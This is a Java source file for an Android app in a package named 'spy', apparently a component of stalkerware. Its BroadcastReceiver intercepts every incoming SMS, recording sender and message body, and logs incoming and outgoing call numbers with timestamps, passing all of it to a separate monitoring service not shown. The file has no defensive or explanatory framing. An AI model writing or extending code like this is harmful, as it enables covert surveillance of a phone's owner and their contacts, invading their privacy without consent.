package com.example.spy;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import android.telephony.SmsMessage;
import android.telephony.TelephonyManager;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.HashMap;
import java.util.Locale;
import java.util.Map;

public class SmsCallReceiver extends BroadcastReceiver {
    private static final String SMS_RECEIVED = "android.provider.Telephony.SMS_RECEIVED";
    private static final String PHONE_STATE = "android.intent.action.PHONE_STATE";
    private static final String NEW_OUTGOING_CALL = "android.intent.action.NEW_OUTGOING_CALL";

    @Override
    public void onReceive(Context context, Intent intent) {
        String action = intent.getAction();
        
        if (SMS_RECEIVED.equals(action)) {
            handleSmsReceived(context, intent);
        } else if (PHONE_STATE.equals(action)) {
            handlePhoneStateChanged(context, intent);
        } else if (NEW_OUTGOING_CALL.equals(action)) {
            handleOutgoingCall(context, intent);
        }
    }

    private void handleSmsReceived(Context context, Intent intent) {
        Bundle bundle = intent.getExtras();
        if (bundle != null) {
            Object[] pdus = (Object[]) bundle.get("pdus");
            String format = bundle.getString("format");
            
            if (pdus != null) {
                for (Object pdu : pdus) {
                    SmsMessage smsMessage = SmsMessage.createFromPdu((byte[]) pdu, format);
                    if (smsMessage != null) {
                        Map<String, Object> smsData = new HashMap<>();
                        smsData.put("sender", smsMessage.getOriginatingAddress());
                        smsData.put("body", smsMessage.getMessageBody());
                        smsData.put("type", "RECEIVED");
                        
                        SimpleDateFormat sdf = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.getDefault());
                        smsData.put("date", sdf.format(new Date()));
                        
                        // Send to monitoring service
                        Intent serviceIntent = new Intent(context, MonitoringService.class);
                        serviceIntent.setAction("SMS_RECEIVED");
                        serviceIntent.putExtra("smsData", (HashMap<String, Object>) smsData);
                        context.startService(serviceIntent);
                    }
                }
            }
        }
    }

    private void handlePhoneStateChanged(Context context, Intent intent) {
        String state = intent.getStringExtra(TelephonyManager.EXTRA_STATE);
        String phoneNumber = intent.getStringExtra(TelephonyManager.EXTRA_INCOMING_NUMBER);
        
        if (TelephonyManager.EXTRA_STATE_RINGING.equals(state)) {
            Map<String, Object> callData = new HashMap<>();
            callData.put("number", phoneNumber != null ? phoneNumber : "Unknown");
            callData.put("type", "INCOMING");
            callData.put("state", "RINGING");
            callData.put("duration", "0");
            
            SimpleDateFormat sdf = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.getDefault());
            callData.put("date", sdf.format(new Date()));
            
            // Send to monitoring service
            Intent serviceIntent = new Intent(context, MonitoringService.class);
            serviceIntent.setAction("CALL_RECEIVED");
            serviceIntent.putExtra("callData", (HashMap<String, Object>) callData);
            context.startService(serviceIntent);
        }
    }

    private void handleOutgoingCall(Context context, Intent intent) {
        String phoneNumber = intent.getStringExtra(Intent.EXTRA_PHONE_NUMBER);
        
        Map<String, Object> callData = new HashMap<>();
        callData.put("number", phoneNumber != null ? phoneNumber : "Unknown");
        callData.put("type", "OUTGOING");
        callData.put("state", "DIALING");
        callData.put("duration", "0");
        
        SimpleDateFormat sdf = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.getDefault());
        callData.put("date", sdf.format(new Date()));
        
        // Send to monitoring service
        Intent serviceIntent = new Intent(context, MonitoringService.class);
        serviceIntent.setAction("CALL_RECEIVED");
        serviceIntent.putExtra("callData", (HashMap<String, Object>) callData);
        context.startService(serviceIntent);
    }
}